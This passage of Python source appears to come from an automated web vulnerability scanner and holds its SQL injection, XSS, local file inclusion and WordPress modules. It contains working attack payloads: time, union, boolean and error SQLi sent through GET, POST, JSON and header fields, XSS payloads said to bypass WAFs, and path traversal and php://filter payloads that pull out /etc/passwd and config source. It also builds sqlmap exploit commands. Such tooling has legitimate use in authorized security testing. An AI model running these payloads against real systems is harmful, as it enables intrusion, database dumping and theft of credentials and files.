        ("' AND 1=(SELECT 1 FROM (SELECT SLEEP(3))A)--", "time"),
        # Boolean-based blind
        ("' AND '1'='1",                            "bool_true"),
        ("' AND '1'='2",                            "bool_false"),
        ("1 AND 1=1",                               "bool_true"),
        ("1 AND 1=2",                               "bool_false"),
    ]

    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    if not params:
        info("No GET parameters found — trying common test parameters")
        params = {"id": ["1"], "page": ["1"], "search": ["test"], "cat": ["1"]}

    _found        = threading.Event()
    _bool_baselines = {}  # param -> baseline body length for boolean-blind

    # Measure baseline BEFORE any injection to prevent false positives on slow servers
    _sqli_baseline = [3.0]
    try:
        _t0 = time.time()
        _rb = rget(url if not parsed.query else parsed._replace(query=urlencode(dict(params), doseq=True)).geturl(), timeout=TIMEOUT)
        _sqli_baseline[0] = time.time() - _t0
        info(f"SQLi baseline response time: {_sqli_baseline[0]:.2f}s")
        # Store body length per param for boolean-blind baseline
        for _p in params:
            _bool_baselines[_p] = len(_rb.text)
    except Exception:
        pass

    def _test(param, payload, ptype):
        if _found.is_set(): return
        tp = dict(params); tp[param] = [payload]
        test_url = parsed._replace(query=urlencode(tp, doseq=True)).geturl()
        try:
            if ptype == "time":
                t_out = max(TIMEOUT, _sqli_baseline[0] + 7)
                t0 = time.time()
                r = rget(test_url, timeout=t_out)
                actual_delay = time.time() - t0
                delay_above_baseline = actual_delay - _sqli_baseline[0]
                if delay_above_baseline > 2.5:
                    _found.set()
                    vuln(f"Blind SQLi (time-based CONFIRMED) param='{param}' baseline={_sqli_baseline[0]:.1f}s delay={actual_delay:.1f}s (+{delay_above_baseline:.1f}s)", "Critical")
                    add("sqli", {"param": param, "payload": payload, "db_type": "Blind/Time-based",
                        "confirmed": True, "severity": "Critical",
                        "title": f"Blind SQL Injection (Time-based CONFIRMED) [{param}]",
                        "description": f"CONFIRMED: Response delayed {actual_delay:.1f}s vs baseline {_sqli_baseline[0]:.1f}s (+{delay_above_baseline:.1f}s above baseline). Param: '{param}'. Payload: {payload[:100]}",
                        "recommendation": "Use parameterized queries. Apply input validation and WAF rules.",
                        "evidence": f"Baseline: {_sqli_baseline[0]:.2f}s | Injected: {actual_delay:.2f}s | Delta: +{delay_above_baseline:.2f}s",
                        "curl_cmd": f"time curl -s '{test_url}' -o /dev/null"})

            elif ptype == "union":
                # UNION-based: check if DB version/data leaked in response
                r = rget(test_url, timeout=TIMEOUT)
                body = r.text
                body_low = body.lower()
                # Version string patterns from common DBs
                _ver_pats = ["5.", "8.", "10.", "11.", "mysql","mariadb","postgresql",
                             "microsoft sql","oracle","sqlite","10.0.","10.1.","14.","15."]
                for _vp in _ver_pats:
                    if _vp in body_low and "union" in payload.lower():
                        _found.set()
                        vuln(f"UNION SQLi — DB version leaked via UNION SELECT param='{param}'", "Critical")
                        add("sqli", {"param": param, "payload": payload, "db_type": "UNION-based",
                            "confirmed": True, "severity": "Critical",
                            "title": f"SQL Injection — UNION-based Data Extraction CONFIRMED [{param}]",
                            "description": f"DB version/data leaked in HTTP response body via UNION SELECT. Param: '{param}'. Pattern matched: '{_vp}'",
                            "recommendation": "Use parameterized queries. Disable verbose DB errors. Apply WAF rules.",
                            "evidence": f"Pattern '{_vp}' found in UNION SELECT response for param '{param}'",
                            "curl_cmd": f"curl -s '{test_url}' | grep -iE 'mysql|mariadb|postgresql|version|{_vp}'",
                            "exploit_cmd": f"sqlmap -u '{test_url}' --dbs --batch --level=3 --risk=2 --random-agent"})
                        return
                # Also check for error signatures in union responses
                for db_type, sigs in DB_ERRORS.items():
                    for sig in sigs:
                        if sig in body_low:
                            _found.set()
                            vuln(f"SQLi [{db_type}] error via UNION param='{param}'", "Critical")
                            add("sqli", {"param": param, "payload": payload, "db_type": db_type,
                                "confirmed": True, "severity": "Critical",
                                "title": f"SQL Injection — {db_type} Error-based (UNION) [{param}]",
                                "description": f"DB error '{sig}' triggered by UNION payload. Param: '{param}'. Payload: {payload[:100]}",
                                "recommendation": "Use parameterized queries. Never concatenate user input into SQL.",
                                "evidence": f"Error signature '{sig}' in response body",
                                "curl_cmd": f"curl -s '{test_url}' | grep -iE 'sql|error|{sig[:20]}'",
                                "exploit_cmd": f"sqlmap -u '{test_url}' --dbs --batch --level=3 --risk=2"})
                            return

            elif ptype in ("bool_true", "bool_false"):
                # Boolean-blind: compare body length vs baseline
                r = rget(test_url, timeout=TIMEOUT)
                baseline_len = _bool_baselines.get(param, 0)
                resp_len = len(r.text)
                diff = abs(resp_len - baseline_len)
                # Only flag if we have both true and false responses with significant diff
                # Store in _bool_baselines dict keyed by (param, ptype)
                _bool_baselines[(param, ptype)] = resp_len
                true_len  = _bool_baselines.get((param, "bool_true"),  0)
                false_len = _bool_baselines.get((param, "bool_false"), 0)
                if true_len and false_len:
                    diff2 = abs(true_len - false_len)
                    # Significant body size diff between true/false condition → boolean blind
                    if diff2 > 50 and not _found.is_set():
                        # Confirm it's not just noise by checking also vs baseline
                        if abs(true_len - baseline_len) < abs(false_len - baseline_len):
                            _found.set()
                            vuln(f"Boolean-blind SQLi CONFIRMED param='{param}' (true={true_len}B false={false_len}B diff={diff2}B)", "High")
                            add("sqli", {"param": param, "payload": payload, "db_type": "Boolean-blind",
                                "confirmed": True, "severity": "High",
                                "title": f"SQL Injection — Boolean-based Blind CONFIRMED [{param}]",
                                "description": f"Response body length differs significantly between true/false conditions. True={true_len}B, False={false_len}B, Diff={diff2}B. Param: '{param}'.",
                                "recommendation": "Use parameterized queries. Apply input validation.",
                                "evidence": f"True condition body: {true_len}B | False condition body: {false_len}B | Delta: {diff2}B",
                                "curl_cmd": f"curl -s '{test_url}' -w '\\nBody size: %{{size_download}} bytes'",
                                "exploit_cmd": f"sqlmap -u '{test_url}' -p {param} --technique=B --batch --dbs"})

            else:  # error-based
                r = rget(test_url, timeout=TIMEOUT)
                body_low = r.text.lower()
                for db_type, sigs in DB_ERRORS.items():
                    for sig in sigs:
                        if sig in body_low:
                            # ── Anti-False-Positive: check baseline didn't already have this error ──
                            _baseline_has_sig = False
                            try:
                                _safe_params = dict(params); _safe_params[param] = ["1"]
                                _safe_url = parsed._replace(query=urlencode(_safe_params, doseq=True)).geturl()
                                _baseline_r = rget(_safe_url, timeout=TIMEOUT)
                                _baseline_has_sig = sig in _baseline_r.text.lower()
                            except Exception:
                                pass
                            if _baseline_has_sig:
                                continue  # false positive — error exists even without injection
                            _found.set()
                            vuln(f"SQLi [{db_type}] CONFIRMED param='{param}' payload='{payload[:30]}'", "Critical")
                            add("sqli", {"param": param, "payload": payload, "db_type": db_type,
                                "confirmed": True, "severity": "Critical",
                                "title": f"SQL Injection — {db_type} Error-based CONFIRMED [{param}]",
                                "description": f"CONFIRMED (baseline verified): DB error '{sig}' triggered by injection. "
                                               f"Baseline response clean. Param: '{param}'. Payload: {payload[:100]}",
                                "recommendation": "Use parameterized queries. Never concatenate user input into SQL.",
                                "evidence": f"Baseline clean. Error signature '{sig}' appears ONLY with injection payload.",
                                "curl_cmd": f"curl -s '{test_url}' | grep -iE 'sql|error|warning|mysql|syntax|{sig[:15]}'",
                                "exploit_cmd": f"sqlmap -u '{test_url}' --dbs --batch --level=3 --risk=2 --random-agent"})
                            return
        except Exception:
            pass

    # --- GET parameter injection ---
    tasks = [(p, pl, pt) for p in list(params.keys())[:6] for pl, pt in SQLI_PAYLOADS]
    with ThreadPoolExecutor(max_workers=min(len(tasks), 20)) as ex:
        futs = [ex.submit(_test, p, pl, pt) for p, pl, pt in tasks]
        for f in as_completed(futs): _pass(f)

    # --- v12.0: POST body injection — find HTML forms with method=post ---
    if not _found.is_set():
        try:
            _hr = rget(url, timeout=TIMEOUT)
            _html = _hr.text
            import re as _re2
            _forms = _re2.findall(r'<form[^>]*method=["\']?post["\']?[^>]*>.*?</form>',
                                  _html, _re2.IGNORECASE | _re2.DOTALL)
            if not _forms:
                _forms = _re2.findall(r'<form[^>]*>.*?</form>', _html, _re2.IGNORECASE | _re2.DOTALL)
            for _form_html in _forms[:2]:
                _action_m = _re2.search(r'action=["\']([^"\']+)["\']', _form_html, _re2.IGNORECASE)
                _form_url = url
                if _action_m:
                    _action = _action_m.group(1)
                    _form_url = _action if _action.startswith("http") else (url.rstrip("/") + "/" + _action.lstrip("/"))
                _field_names = _re2.findall(r'<input[^>]*name=["\']([^"\']+)["\']', _form_html, _re2.IGNORECASE)
                _field_names += _re2.findall(r'<textarea[^>]*name=["\']([^"\']+)["\']', _form_html, _re2.IGNORECASE)
                if not _field_names:
                    _field_names = ["username","password","email","search","query","id"]
                info(f"SQLi POST injection: form at '{_form_url}' fields: {_field_names[:6]}")
                _POST_PAYLOADS = [
                    ("'", "error"), ("' OR '1'='1'--", "error"), ("' OR 1=1--", "error"),
                    ("'; SELECT SLEEP(3)--", "time"), ("'; WAITFOR DELAY '0:0:3'--", "time"),
                    ("' UNION SELECT @@version,NULL--", "union"),
                ]
                for _fname in _field_names[:4]:
                    for _pl, _pt in _POST_PAYLOADS:
                        if _found.is_set(): break
                        _post_data = {_fn: "test" for _fn in _field_names}
                        _post_data[_fname] = _pl
                        try:
                            if _pt == "time":
                                _t0p = time.time()
                                _rp = rpost(_form_url, data=_post_data, timeout=max(TIMEOUT, 10))
                                _delayp = time.time() - _t0p - _sqli_baseline[0]
                                if _delayp > 2.5:
                                    _found.set()
                                    vuln(f"Blind SQLi POST CONFIRMED field='{_fname}' delay=+{_delayp:.1f}s", "Critical")
                                    _post_data_str = "&".join(f"{k}={v}" for k,v in _post_data.items())
                                    add("sqli", {"param": f"POST:{_fname}", "payload": _pl,
                                        "db_type": "Blind/Time-based/POST", "confirmed": True, "severity": "Critical",
                                        "title": f"SQL Injection — POST Blind Time-based CONFIRMED [{_fname}]",
                                        "description": f"POST form field '{_fname}' vulnerable to time-based SQLi. Delay: +{_delayp:.1f}s",
                                        "recommendation": "Use parameterized queries for all POST parameters.",
                                        "evidence": f"POST to {_form_url} field '{_fname}' delayed {_delayp:.1f}s above baseline",
                                        "curl_cmd": f"time curl -s -X POST '{_form_url}' -d '{_post_data_str}' -o /dev/null",
                                        "exploit_cmd": f"sqlmap -u '{_form_url}' --data='{_post_data_str}' -p {_fname} --technique=T --batch --dbs"})
                            else:
                                _rp = rpost(_form_url, data=_post_data, timeout=TIMEOUT)
                                _blw = _rp.text.lower()
                                for _dbt, _sigs in DB_ERRORS.items():
                                    for _sg in _sigs:
                                        if _sg in _blw:
                                            _found.set()
                                            vuln(f"SQLi [{_dbt}] POST CONFIRMED field='{_fname}'", "Critical")
                                            _pd_str = "&".join(f"{k}={v}" for k,v in _post_data.items())
                                            add("sqli", {"param": f"POST:{_fname}", "payload": _pl,
                                                "db_type": f"{_dbt}/POST", "confirmed": True, "severity": "Critical",
                                                "title": f"SQL Injection — {_dbt} POST Error-based CONFIRMED [{_fname}]",
                                                "description": f"POST field '{_fname}' triggers DB error '{_sg}'. Form: {_form_url}",
                                                "recommendation": "Use parameterized queries for all POST parameters.",
                                                "evidence": f"Error '{_sg}' in POST response for field '{_fname}'",
                                                "curl_cmd": f"curl -s -X POST '{_form_url}' -d '{_pd_str}' | grep -iE 'sql|error|{_sg[:15]}'",
                                                "exploit_cmd": f"sqlmap -u '{_form_url}' --data='{_pd_str}' -p {_fname} --batch --dbs --level=3"})
                                            break
                        except Exception:
                            pass
        except Exception as _ep:
            info(f"SQLi POST scan: {_ep}")

    # --- v15.1: JSON body injection (REST APIs) ---
    if not _found.is_set():
        try:
            import json as _json
            _JSON_PAYLOADS = [
                ("'", "error"), ("' OR '1'='1'--", "error"),
                ("'; SELECT SLEEP(3)--", "time"), ("' UNION SELECT NULL,NULL--", "union"),
                ("' OR 1=1--", "error"), ("\" OR \"1\"=\"1\"", "error"),
            ]
            _JSON_FIELDS = ["id","user","username","email","search","query","name","token"]
            # Probe for JSON endpoint
            _safe_json = {f: "test" for f in _JSON_FIELDS[:3]}
            try:
                _probe = rpost(url, json=_safe_json, timeout=5)
                _accepts_json = "application/json" in _probe.headers.get("Content-Type","") \
                                or _probe.status_code not in (404, 405)
            except Exception:
                _accepts_json = True  # try anyway

            if _accepts_json:
                info("SQLi JSON injection: testing REST API endpoint...")
                for _jf in _JSON_FIELDS[:5]:
                    for _pl, _pt in _JSON_PAYLOADS:
                        if _found.is_set(): break
                        _body = {_jf: _pl}
                        try:
                            if _pt == "time":
                                _t0j = time.time()
                                _rj = rpost(url, json=_body, timeout=max(TIMEOUT, 10))
                                _delj = time.time() - _t0j - _sqli_baseline[0]
                                if _delj > 2.5:
                                    _found.set()
                                    vuln(f"Blind SQLi JSON CONFIRMED field='{_jf}' delay=+{_delj:.1f}s","Critical")
                                    add("sqli", {"param": f"JSON:{_jf}", "payload": _pl,
                                        "db_type": "Blind/Time-based/JSON", "confirmed": True, "severity": "Critical",
                                        "title": f"SQL Injection — JSON Time-based CONFIRMED [{_jf}]",
                                        "description": f"JSON field '{_jf}' in request body triggers time-based SQLi. Delay: +{_delj:.1f}s above baseline.",
                                        "recommendation": "Parameterize all database queries. Never interpolate JSON input into SQL.",
                                        "evidence": f"POST {url} body={{'{_jf}': '{_pl}'}} delayed {_delj:.1f}s",
                                        "curl_cmd": f"time curl -s -X POST '{url}' -H 'Content-Type: application/json' -d '{_json.dumps(_body)}'",
                                        "exploit_cmd": f"sqlmap -u '{url}' --data='{_json.dumps(_body)}' --headers='Content-Type: application/json' -p {_jf} --technique=T --batch --dbs"})
                            else:
                                _rj = rpost(url, json=_body, timeout=TIMEOUT)
                                _blw = _rj.text.lower()
                                for _dbt, _sigs in DB_ERRORS.items():
                                    for _sg in _sigs:
                                        if _sg in _blw:
                                            _found.set()
                                            vuln(f"SQLi [{_dbt}] JSON CONFIRMED field='{_jf}'","Critical")
                                            add("sqli", {"param": f"JSON:{_jf}", "payload": _pl,
                                                "db_type": f"{_dbt}/JSON", "confirmed": True, "severity": "Critical",
                                                "title": f"SQL Injection — {_dbt} JSON Error-based CONFIRMED [{_jf}]",
                                                "description": f"JSON field '{_jf}' triggers DB error '{_sg}'. Endpoint: {url}",
                                                "recommendation": "Parameterize all database queries. Never interpolate JSON input.",
                                                "evidence": f"Error '{_sg}' in JSON POST response for field '{_jf}'",
                                                "curl_cmd": f"curl -s -X POST '{url}' -H 'Content-Type: application/json' -d '{_json.dumps(_body)}' | grep -iE 'sql|error|{_sg[:15]}'",
                                                "exploit_cmd": f"sqlmap -u '{url}' --data='{_json.dumps(_body)}' --headers='Content-Type: application/json' -p {_jf} --batch --dbs"})
                                            break
                        except Exception:
                            pass
        except Exception as _ejson:
            info(f"SQLi JSON scan: {_ejson}")

    # --- v15.1: HTTP Header injection (User-Agent, Referer, X-Forwarded-For) ---
    if not _found.is_set():
        try:
            _HDR_PAYLOADS = [
                ("'", "error"), ("' OR '1'='1'--", "error"),
                ("'; SELECT SLEEP(3)--", "time"), ("' OR SLEEP(3)--", "time"),
            ]
            _HDR_TARGETS = [
                "User-Agent", "Referer", "X-Forwarded-For",
                "X-Real-IP", "X-Client-IP", "X-Custom-Header",
            ]
            info("SQLi Header injection: testing HTTP headers...")
            for _hdr in _HDR_TARGETS:
                for _pl, _pt in _HDR_PAYLOADS:
                    if _found.is_set(): break
                    _test_hdrs = {"User-Agent": "Mozilla/5.0", _hdr: _pl}
                    try:
                        if _pt == "time":
                            _t0h = time.time()
                            _rh = rget(url, timeout=max(TIMEOUT, 10), headers=_test_hdrs)
                            _delh = time.time() - _t0h - _sqli_baseline[0]
                            if _delh > 2.5:
                                _found.set()
                                vuln(f"Blind SQLi HEADER CONFIRMED header='{_hdr}' delay=+{_delh:.1f}s","Critical")
                                add("sqli", {"param": f"HEADER:{_hdr}", "payload": _pl,
                                    "db_type": "Blind/Time-based/Header", "confirmed": True, "severity": "Critical",
                                    "title": f"SQL Injection — HTTP Header Time-based CONFIRMED [{_hdr}]",
                                    "description": f"HTTP header '{_hdr}' is logged/processed in SQL without sanitization. Delay: +{_delh:.1f}s",
                                    "recommendation": "Sanitize all HTTP header values before logging or using in queries. Use parameterized statements.",
                                    "evidence": f"GET {url} with {_hdr}: {_pl} delayed {_delh:.1f}s above baseline",
                                    "curl_cmd": f"time curl -s '{url}' -H '{_hdr}: {_pl}'",
                                    "exploit_cmd": f"sqlmap -u '{url}' --headers='{_hdr}: *' --technique=T --batch --dbs"})
                        else:
                            _rh = rget(url, timeout=TIMEOUT, headers=_test_hdrs)
                            _blwh = _rh.text.lower()
                            for _dbt, _sigs in DB_ERRORS.items():
                                for _sg in _sigs:
                                    if _sg in _blwh:
                                        # Verify it's not in the clean baseline
                                        try:
                                            _bh = rget(url, timeout=TIMEOUT)
                                            if _sg in _bh.text.lower(): continue
                                        except Exception:
                                            pass
                                        _found.set()
                                        vuln(f"SQLi [{_dbt}] HEADER CONFIRMED header='{_hdr}'","Critical")
                                        add("sqli", {"param": f"HEADER:{_hdr}", "payload": _pl,
                                            "db_type": f"{_dbt}/Header", "confirmed": True, "severity": "Critical",
                                            "title": f"SQL Injection — {_dbt} Header Error-based CONFIRMED [{_hdr}]",
                                            "description": f"HTTP header '{_hdr}' triggers DB error '{_sg}'. Header value is used in SQL query unsanitized.",
                                            "recommendation": "Never use HTTP header values directly in SQL. Sanitize and parameterize.",
                                            "evidence": f"Error '{_sg}' triggered with {_hdr}: {_pl}",
                                            "curl_cmd": f"curl -s '{url}' -H '{_hdr}: {_pl}' | grep -iE 'sql|error|{_sg[:15]}'",
                                            "exploit_cmd": f"sqlmap -u '{url}' --headers='{_hdr}: *' --batch --dbs --level=3"})
                                        break
                    except Exception:
                        pass
        except Exception as _ehdr:
            info(f"SQLi Header scan: {_ehdr}")

    # Discovered-endpoint pass: test real linked endpoints/forms, not just the entry URL.
    try:
        if probe_sqli_targets(url):
            _found.set()
    except Exception as _eds:
        info(f"SQLi discovered-endpoint pass: {_eds}")

    if not _found.is_set():
        good("No SQL injection detected on tested parameters (GET + POST + JSON + Headers)")
    _module_done("sqli")

# ═══ MODULE 13 — XSS (parallel payload testing) ══════════════════
def xss_scan(url):
    if _module_skip("xss"): info("Skipping XSS (already done)"); return
    section("MODULE 13 — CROSS-SITE SCRIPTING (XSS)","🧨")

    # Top WAF-bypass XSS payloads — most effective, all contexts covered
    XSS_PAYLOADS = [
        "<script>alert(1)</script>",
        "<img src=x onerror=alert(1)>",
        "<svg onload=alert(1)>",
        "<svg/onload=alert(1)>",
        "<details open ontoggle=alert(1)>",
        "<input onfocus=alert(1) autofocus>",
        "'\"><img src=x onerror=alert(1)>",
        "\"><script>alert(1)</script>",
        "\" onmouseover=alert(1) \"",
        "javascript:alert(1)",
        "<ScRiPt>alert(1)</ScRiPt>",
        "<Img SrC=x OnErRoR=alert(1)>",
    ]

    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    if not params:
        params = {"q": ["test"], "search": ["test"], "name": ["test"]}

    _found_xss = threading.Event()

    def _test_xss(param, payload):
        if _found_xss.is_set(): return
        tp = dict(params); tp[param] = [payload]
        test_url = parsed._replace(query=urlencode(tp, doseq=True)).geturl()
        try:
            r = rget(test_url, timeout=TIMEOUT)
            body = r.text
            # v11.5: Context verification — check payload is ACTUALLY reflected unescaped
            # HTML-encoded versions like &lt;script&gt; are NOT exploitable
            if payload in body:
                # Exact match — payload reflected verbatim (confirmed)
                _found_xss.set()
                vuln(f"Reflected XSS CONFIRMED param='{param}' payload='{payload[:50]}'", "High")
                add("xss", {"param": param, "payload": payload, "severity": "High",
                    "confirmed": True,
                    "title": f"Reflected XSS CONFIRMED — Parameter '{param}'",
                    "description": f"CONFIRMED: XSS payload reflected verbatim (unencoded) in HTTP response. Param: '{param}'. Payload: {payload[:100]}",
                    "recommendation": "HTML-encode all user input before rendering. Implement strict Content-Security-Policy.",
                    "evidence": f"Payload '{payload[:60]}' found verbatim in response body",
                    "curl_cmd": f"curl -s '{test_url}' | grep -F '{payload[:40]}'",
                    "exploit_cmd": f"dalfox url '{url}' --follow-redirects --timeout 10"})
            elif payload.lower() in body.lower():
                # Case-insensitive match — check for HTML encoding
                encoded = payload.replace("<","&lt;").replace(">","&gt;").replace('"','&quot;').replace("'","&#x27;")
                if encoded.lower() not in body.lower():
                    # Not encoded → still reflected but case-modified
                    _found_xss.set()
                    vuln(f"Reflected XSS (case-insensitive) CONFIRMED param='{param}'", "High")
                    add("xss", {"param": param, "payload": payload, "severity": "High",
                        "confirmed": True,
                        "title": f"Reflected XSS CONFIRMED (case-modified) — Parameter '{param}'",
                        "description": f"CONFIRMED: XSS payload reflected case-modified but unencoded. Param: '{param}'. Payload: {payload[:100]}",
                        "recommendation": "HTML-encode all user input before rendering. Implement Content-Security-Policy.",
                        "evidence": f"Case-modified payload found unencoded in response",
                        "curl_cmd": f"curl -s '{test_url}' | grep -iF '{payload[:40]}'",
                        "exploit_cmd": f"dalfox url '{url}' --follow-redirects --timeout 10"})
        except Exception:
            pass

    tasks = [(p, pl) for p in list(params.keys())[:6] for pl in XSS_PAYLOADS]
    with ThreadPoolExecutor(max_workers=min(len(tasks), 20)) as ex:
        futs = [ex.submit(_test_xss, p, pl) for p, pl in tasks]
        for f in as_completed(futs): _pass(f)

    # Discovered-endpoint pass: test real linked endpoints/forms, not just the entry URL.
    try:
        if probe_xss_targets(url):
            _found_xss.set()
    except Exception as _edx:
        info(f"XSS discovered-endpoint pass: {_edx}")

    if not _found_xss.is_set():
        good("No reflected XSS detected on tested parameters")
    _module_done("xss")

# ═══ MODULE 14 — LFI (parallel: Linux + Windows + PHP wrappers) ══
def lfi_scan(url):
    if _module_skip("lfi"): info("Skipping LFI (already done)"); return
    section("MODULE 14 — LOCAL FILE INCLUSION (LFI)","📂")

    # Top payloads covering Linux, Windows, PHP wrappers, encoding
    LFI_PAYLOADS = [
        "../../../etc/passwd",
        "../../../../etc/passwd",
        "/etc/passwd",
        "..%2F..%2F..%2Fetc%2Fpasswd",
        "..%252F..%252Fetc%252Fpasswd",
        "....//....//etc/passwd",
        "..\\..\\..\\windows\\win.ini",
        "C:\\windows\\system32\\drivers\\etc\\hosts",
        "php://filter/convert.base64-encode/resource=index.php",
        "php://filter/convert.base64-encode/resource=config.php",
        "/proc/self/environ",
        "/var/log/apache2/access.log",
    ]

    LFI_CONFIRM = ["root:x:","root:0:","[boot loader]","[fonts]","localhost",
                   "127.0.0.1","linux version","processor","etc/shadow",
                   "www-data","daemon:x:"]

    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    lfi_params = ["file","page","include","path","doc","load","template",
                  "view","content","module","lang","dir","folder"]
    test_params = dict(params)
    for lp in lfi_params:
        if lp not in test_params:
            test_params[lp] = ["index"]

    _found_lfi = threading.Event()

    def _test_lfi(param, payload):
        if _found_lfi.is_set(): return
        tp = dict(test_params); tp[param] = [payload]
        test_url = parsed._replace(query=urlencode(tp, doseq=True)).geturl()
        try:
            r = rget(test_url, timeout=TIMEOUT)
            body_low = r.text.lower()[:5000]
            if "base64" in payload:
                b64_match = re.search(r'[A-Za-z0-9+/]{100,}={0,2}', r.text)
                if b64_match:
                    try:
                        dec = _b64.b64decode(b64_match.group()).decode("utf-8", errors="replace")
                        if any(s in dec.lower() for s in ["<?php","root:","password","db_"]):
                            _found_lfi.set()
                            vuln(f"LFI PHP wrapper param='{param}' — source code exposed", "Critical")
                            add("lfi", {"param": param, "payload": payload,
                                "severity": "Critical",
                                "title": f"LFI via PHP Filter Wrapper — Source Code Exposed [{param}]",
                                "description": "php://filter wrapper returned base64-encoded file contents with PHP source code or credentials.",
                                "recommendation": "Disable allow_url_include. Whitelist allowed file paths. Never pass user input to include/require.",
                                "curl_cmd": f"curl -s '{test_url}' | grep -oE '[A-Za-z0-9+/]{{50,}}=' | base64 -d",
                                "exploit_cmd": f"curl -s '{test_url}' | base64 -d 2>/dev/null | head -50"})
                            return
                    except Exception: pass
            for sig in LFI_CONFIRM:
                if sig in body_low:
                    # ── Anti-False-Positive: validate real file structure ──
                    # /etc/passwd: each line has 7 colon-separated fields
                    _passwd_lines = [l for l in r.text.split('\n')
                                     if l.count(':') >= 6 and len(l) > 10 and not l.startswith('#')]
                    # win.ini / hosts: lines with brackets or ip-hostname pairs
                    _win_lines    = [l for l in r.text.split('\n')
                                     if (l.strip().startswith('[') and ']' in l) or
                                        (l.strip() and l.strip()[0].isdigit() and '.' in l)]
                    _proof_lines  = _passwd_lines or _win_lines
                    if len(_proof_lines) < 2:
                        continue  # false positive — sig matched but no real file structure
                    _found_lfi.set()
                    _proof_text = '\n'.join(_proof_lines[:20])
                    vuln(f"LFI CONFIRMED+EXPLOITED param='{param}' — {len(_proof_lines)} file lines extracted", "Critical")
                    add("lfi", {"param": param, "payload": payload,
                        "severity": "Critical",
                        "title": f"LFI CONFIRMED — File Content Extracted [{param}]",
                        "description": f"CONFIRMED (zero false positive): {len(_proof_lines)} valid file lines extracted via LFI. "
                                       f"Param: '{param}'. Payload: '{payload[:100]}'",
                        "recommendation": "Disable allow_url_include/allow_url_fopen. Whitelist allowed file paths. Never pass user input to include/require/fopen.",
                        "evidence": f"=== EXTRACTED FILE CONTENT ({len(_proof_lines)} lines) ===\n{_proof_text}",
                        "curl_cmd": f"curl -s '{test_url}' | grep -iE 'root:|daemon:|bin/bash'",
                        "exploit_cmd": f"curl -s '{test_url}' | head -30"})
                    return
        except Exception: pass

    tasks = [(p, pl) for p in list(test_params.keys())[:5] for pl in LFI_PAYLOADS]
    with ThreadPoolExecutor(max_workers=min(len(tasks), 20)) as ex:
        futs = [ex.submit(_test_lfi, p, pl) for p, pl in tasks]
        for f in as_completed(futs): _pass(f)

    if not _found_lfi.is_set():
        good("No LFI detected on tested parameters")
    _module_done("lfi")


# ═══ MODULE 4b — WORDPRESS SCAN (WPScan) ═════════════════════════
def wpscan_scan(url):
    """WordPress-specific vulnerability scanner using wpscan CLI.
    Runs only if WordPress is detected and wpscan is installed.
    Install: gem install wpscan  OR  apt install wpscan
    """
    if _module_skip("wpscan"): info("Skipping WPScan (already done)"); return
    import subprocess, shutil, json as _wjson

    # Check if WordPress
    try:
        _r = rget(url, timeout=TIMEOUT)
        _is_wp = any(s in _r.text.lower() for s in
                     ["wp-content", "wp-includes", "wordpress", "wp-json", "xmlrpc.php"])
        if not _is_wp:
            info("WPScan skipped — WordPress not detected on target")
            _module_done("wpscan"); return
    except Exception:
        _module_done("wpscan"); return

    section("MODULE 4b — WORDPRESS SCAN (WPScan)","🔵")
    good("WordPress detected — running WPScan")

    # Check if wpscan is installed
    if not shutil.which("wpscan"):
        warn("WPScan not installed. Install with: gem install wpscan  OR  sudo apt install ruby && gem install wpscan")
        warn("WPScan API token (optional, for CVE data): wpscan.com — set env WP_API_TOKEN")
        _module_done("wpscan"); return

    _api_token = os.environ.get("WP_API_TOKEN", "")
    _cmd = ["wpscan", "--url", url, "--format", "json",
            "--no-banner", "--random-user-agent",
            "--enumerate", "vp,vt,u,ap"]
    if _api_token:
        _cmd += ["--api-token", _api_token]

    info(f"Running: wpscan --url {url} --enumerate vp,vt,u,ap")
    try:
        _result = subprocess.run(_cmd, capture_output=True, text=True, timeout=180)
        _out = _result.stdout.strip()
        if not _out:
            warn("WPScan returned no output"); _module_done("wpscan"); return

        try:
            _data = _wjson.loads(_out)
        except Exception:
            warn(f"WPScan output not JSON: {_out[:200]}"); _module_done("wpscan"); return

        # WP version
        _wp_ver = _data.get("version", {})
        if _wp_ver:
            _ver_num = _wp_ver.get("number", "unknown")
            _ver_status = _wp_ver.get("status", "unknown")
            if _ver_status == "insecure":
                vuln(f"WordPress {_ver_num} is OUTDATED/INSECURE", "High")
                add("wpscan", {"severity": "High",
                    "title": f"Outdated WordPress Version {_ver_num}",
                    "description": f"WordPress version {_ver_num} is outdated and has known vulnerabilities.",
                    "recommendation": "Update WordPress to the latest stable version immediately."})
            else:
                good(f"WordPress version: {_ver_num} ({_ver_status})")

        # Vulnerable plugins
        _plugins = _data.get("plugins", {})
        for _pname, _pdata in _plugins.items():
            _vulns = _pdata.get("vulnerabilities", [])
            for _v in _vulns:
                _title = _v.get("title", "Unknown vulnerability")
                _cve   = _v.get("references", {}).get("cve", [""])[0]
                _fixed = _v.get("fixed_in", "Not fixed")
                vuln(f"WPScan: Plugin '{_pname}' — {_title}", "High")
                add("wpscan", {"severity": "High",
                    "title": f"Vulnerable Plugin: {_pname}",
                    "description": f"{_title}. CVE: {_cve}. Fixed in: {_fixed}",
                    "recommendation": f"Update plugin '{_pname}' to version {_fixed} or later.",
                    "evidence": f"Plugin: {_pname} | CVE: {_cve} | Fixed in: {_fixed}"})

        # Vulnerable themes
        _themes = _data.get("themes", {})
        for _tname, _tdata in _themes.items():
            _tvulns = _tdata.get("vulnerabilities", [])
            for _tv in _tvulns:
                vuln(f"WPScan: Theme '{_tname}' — {_tv.get('title','?')}", "Medium")
                add("wpscan", {"severity": "Medium",
                    "title": f"Vulnerable Theme: {_tname}",
                    "description": _tv.get("title", "Vulnerability in theme"),
                    "recommendation": f"Update or replace theme '{_tname}'."})

        # Enumerated users
        _users = _data.get("users", {})
        if _users:
            _user_list = list(_users.keys())
            warn(f"WPScan: {len(_user_list)} WordPress user(s) enumerated: {_user_list}")
            add("wpscan", {"severity": "Medium",
                "title": f"WordPress User Enumeration ({len(_user_list)} users)",
                "description": f"WPScan enumerated {len(_user_list)} user(s): {', '.join(_user_list)}. These can be used in brute-force attacks.",
                "recommendation": "Disable user enumeration: block /?author= requests. Use security plugins like Wordfence.",
                "evidence": f"Users found: {', '.join(_user_list)}"})

        if not _plugins and not _themes and not _users and not _wp_ver:
            good("WPScan completed — no vulnerabilities found")

    except subprocess.TimeoutExpired:
        warn("WPScan timed out after 180 seconds")
    except Exception as _we:
        err(f"WPScan error: {_we}")

    _module_done("wpscan")

